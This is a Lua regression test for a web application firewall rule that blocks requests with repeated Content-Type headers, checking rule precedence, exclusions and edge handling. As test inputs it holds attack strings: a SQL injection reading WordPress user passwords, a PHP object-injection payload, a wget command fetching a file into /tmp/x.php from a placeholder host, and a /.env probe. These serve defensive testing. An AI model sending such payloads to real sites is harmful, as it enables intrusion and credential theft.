-- Rule 613 (WAF_CT_ANOMALY:CT_REPEATED): more than one Content-Type line is a
-- 403, in cfm_waf and through cfm.lua; its ban is held, so an armed rule on the
-- same request keeps the headline; 604 stays the challenge behind it.

local H = dofile("scripts/tests/cfm_lua_harness.lua")
local fails = 0
local function check(cond, msg)
  if cond then return end
  fails = fails + 1
  io.stderr:write("FAIL: " .. msg .. "\n")
end

local waf = H.real_waf()
-- What cfm-edge's engine says of two lines (604's CT_NON_STRING, 613), and of the payloads below.
_G.ngx = _G.ngx or { now = function() return 1000 end, log = function() end, WARN = 1, ERR = 0 }
local engine = dofile("scripts/tests/waf_engine_stub.lua")
engine.says(function(q)
  local list, ct = {}, q.headers["content-type"] or q.headers["Content-Type"]
  if type(ct) == "table" and #ct > 1 then list = { { 604, "CT_NON_STRING" }, { 613, "CT_REPEATED" } } end
  if q.query:find("UNION+SELECT", 1, true) then list[#list + 1] = { 301, "SQLI" } end
  if q.query:find("data=O:8:", 1, true) then list[#list + 1] = { 329, "PLAIN" } end
  if q.query:find("wget+http", 1, true) then list[#list + 1] = { 331, "FETCH_TO_EXEC" } end
  if (q.headers["authorization"] or ""):find("^Basic QUFB") then list[#list + 1] = { 10032, "BASIC_OVERSIZE", nil, 15000 } end
  if q.uri == "/.env" then list[#list + 1] = { 104, "ENV" } end
  return list
end)
local FORM = "application/x-www-form-urlencoded"
local MP = "multipart/form-data; boundary=x"
local function req(ct, t)
  t = t or {}
  local c = { uri = t.uri or "/contact", args = t.args or "", method = t.method or "POST", body = t.body or "a=1",
              ip = "198.51.100.7", host = "shop.example", cookie = "",
              headers = { ["User-Agent"] = "Mozilla/5.0", ["Accept"] = "*/*", ["content-type"] = ct } }
  for k, v in pairs(t.ctx or {}) do c[k] = v end
  return c
end
local function run(c)
  local hit, reason, _, action, hits, rid = waf.check(c)
  local ids = {}
  for _, h in ipairs(hits or {}) do ids[tonumber(h.waf_rule_id) or 0] = h.action end
  return { hit = hit, reason = reason, action = action, rid = tonumber(rid), ids = ids }
end
local function d(r) return tostring(r.reason) .. " " .. tostring(r.action) .. " " .. tostring(r.rid) end

for _, ct in ipairs({ { FORM, MP } }) do
  for _, m in ipairs({ "POST", "GET", "PUT" }) do
    local r = run(req(ct, { method = m }))
    check(r.action == "block" and r.rid == 613 and r.reason == "WAF_CT_ANOMALY:CT_REPEATED",
      m .. " {" .. table.concat(ct, " | ") .. "}: 613 blocks (got " .. d(r) .. ")")
    check(r.ids[604] == "challenge_v2", "604 rides along as the challenge")
  end
end
-- The last block rule: whatever rule names the payload keeps the headline,
-- early or late, armed or held.
for _, t in ipairs({
  { 301, { args = "q=1'+UNION+SELECT+user,password+FROM+wp_users--+-" } },
  { 329, { args = 'data=O:8:"stdClass":1:{s:1:"a";s:1:"b";}' } },
  { 331, { args = "c=wget+http://198.51.100.9/a.txt+-O+/tmp/x.php" } },
  { 104, { uri = "/.env", method = "GET" } },
}) do
  local want, q = t[1], t[2]
  local one, two = run(req(FORM, q)), run(req({ FORM, FORM }, q))
  check(one.action == "block" and one.rid == want, "one line: rule " .. want .. " blocks (got " .. d(one) .. ")")
  check(two.action == "block" and two.rid == want, "two lines: rule " .. want .. " keeps the headline (got " .. d(two) .. ")")
end
do -- 10032, a long Authorization header
  local c = req({ FORM, FORM }, { method = "GET" })
  c.headers["authorization"] = "Basic " .. string.rep("QUFB", 5000)
  local r = run(c)
  check(r.action == "block" and r.rid == 10032, "10032 keeps the headline (got " .. d(r) .. ")")
end
-- No block rule after it in the source: only 612, 530 and 531, none a block.
do
  local f = assert(io.open("configs/lua/cfm_waf.lua")); local src = f:read("*a"); f:close()
  local at = src:find('record("WAF_CT_ANOMALY:CT_REPEATED"', 1, true)
  local stop = src:find("\n  ::done::", 1, true)
  local after = {}
  for id in src:sub(at, stop):gmatch("record%([^\n]-RULE_IDS%.([%w_]+)") do after[#after + 1] = id end
  check(table.concat(after, " ") == "rule_content_type_repeated rule_fetch_metadata_missing rule_wc_cart_get_crawl rule_wc_wishlist_get_crawl",
    "rules from 613 to the end: " .. table.concat(after, " "))
end
-- Switched off or excluded: 604's challenge, as before the rule.
do
  local r = run(req({ FORM, MP }, { ctx = { skip_rule_ids = { [613] = true } } }))
  check(r.rid == 604 and r.action == "challenge_v2", "613 excluded: 604 challenges (got " .. d(r) .. ")")
  -- 604 excluded or disabled let such a client through before 613: still does.
  r = run(req({ FORM, MP }, { ctx = { skip_rule_ids = { [604] = true } } }))
  check(not r.hit, "604 excluded: 613 stands down (got " .. d(r) .. ")")
  waf.set_rule("rule_content_type_anomaly", "disabled")
  r = run(req({ FORM, MP }))
  check(not r.hit, "604 disabled: 613 stands down (got " .. d(r) .. ")")
  waf.set_rule("rule_content_type_anomaly", "challenge_v2")
  waf.set_rule("rule_content_type_repeated", "disabled")
  r = run(req({ FORM, MP }))
  check(r.rid == 604 and r.action == "challenge_v2", "613 disabled: 604 challenges (got " .. d(r) .. ")")
  waf.set_rule("rule_content_type_repeated", "block")
  -- A site owner's WAF switch keeps WAF_CVE / WAF_WEBSHELL only.
  r = run(req({ FORM, MP }, { ctx = { critical_only = true } }))
  check(r.ids[613] == nil, "critical_only: not a kept family (got " .. d(r) .. ")")
end

-- Through cfm.lua.
local function edge(ct, joined)
  return H.run{ method = "POST", uri = "/contact", args = "", body = "a=1",
    headers = { ["content-type"] = ct, ["user-agent"] = "Mozilla/5.0", host = "shop.example" },
    vars = { http_content_type = joined, http_content_length = "3" } }
end
do
  local r = edge({ FORM, MP }, FORM .. ", " .. MP)
  check(r.ok and r.exited == 403 and r.action == "block",
    "cfm.lua: refused (ok=" .. tostring(r.ok) .. " exit=" .. tostring(r.exited) .. " err=" .. tostring(r.err) .. ")")
  r = edge(FORM, FORM)
  check(r.ok and r.exited ~= 403, "cfm.lua: one line is served (exit=" .. tostring(r.exited) .. ")")
end

if fails > 0 then
  io.stderr:write(fails .. " failure(s)\n")
  os.exit(1)
end
print("cfm_waf_ct_repeated_test: ok")
